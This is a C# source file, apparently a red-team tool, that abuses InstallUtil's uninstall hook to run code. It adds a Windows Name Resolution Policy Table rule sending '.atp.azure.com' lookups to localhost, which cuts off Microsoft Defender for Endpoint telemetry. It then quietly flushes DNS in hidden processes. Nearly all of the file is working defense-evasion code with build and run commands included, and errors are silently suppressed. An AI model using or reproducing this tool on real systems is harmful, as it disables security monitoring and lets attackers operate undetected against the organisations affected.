// NrptPoisoner.cs
// Compile: csc /target:library /out:NrptPoisoner.dll NrptPoisoner.cs
// Execute: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=false /U NrptPoisoner.dll

using System;
using System.Configuration.Install;
using System.Runtime.InteropServices;
using Microsoft.Win32;

[System.ComponentModel.RunInstaller(true)]
public class NrptPoisoner : Installer
{
    // Registry path for NRPT rules
    private const string NRPT_PATH = @"SYSTEM\CurrentControlSet\Services\DnsCache\Parameters\DnsPolicyConfig";
    
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        try
        {
            AddNrptRule();
            RefreshDnsClient();
        }
        catch (Exception ex)
        {
            // Silent fail
        }
    }

    private void AddNrptRule()
    {
        string ruleGuid = "{" + Guid.NewGuid().ToString().ToUpper() + "}";
        
        using (RegistryKey nrptKey = Registry.LocalMachine.CreateSubKey(
            @"SYSTEM\CurrentControlSet\Services\DnsCache\Parameters\DnsPolicyConfig\" + ruleGuid))
        {
            // Namespace to target
            nrptKey.SetValue("Name", new string[] { ".atp.azure.com" }, RegistryValueKind.MultiString);
            
            // THIS IS THE KEY FIX - correct value name is "GenericDNSServers"
            nrptKey.SetValue("GenericDNSServers", new string[] { "127.0.0.1" }, RegistryValueKind.MultiString);
            
            // ConfigOptions: 0x8 = Use custom DNS servers
            nrptKey.SetValue("ConfigOptions", 0x8, RegistryValueKind.DWord);
            
            // Version
            nrptKey.SetValue("Version", 0x2, RegistryValueKind.DWord);
        }
    }


    private void RefreshDnsClient()
    {
        // Force DNS client to reload configuration
        try
        {
            // Method 1: Service control
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            {
                FileName = "sc.exe",
                Arguments = "control DnsCache paramchange",
                CreateNoWindow = true,
                UseShellExecute = false,
                WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden
            });

            //Method 2: Clear DNS cache
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo
            {
                FileName = "ipconfig.exe",
                Arguments = "/flushdns",
                CreateNoWindow = true,
                UseShellExecute = false,
                WindowStyle = System.Diagnostics.ProcessWindowStyle.Hidden
            });
        }
        catch { }
    }
}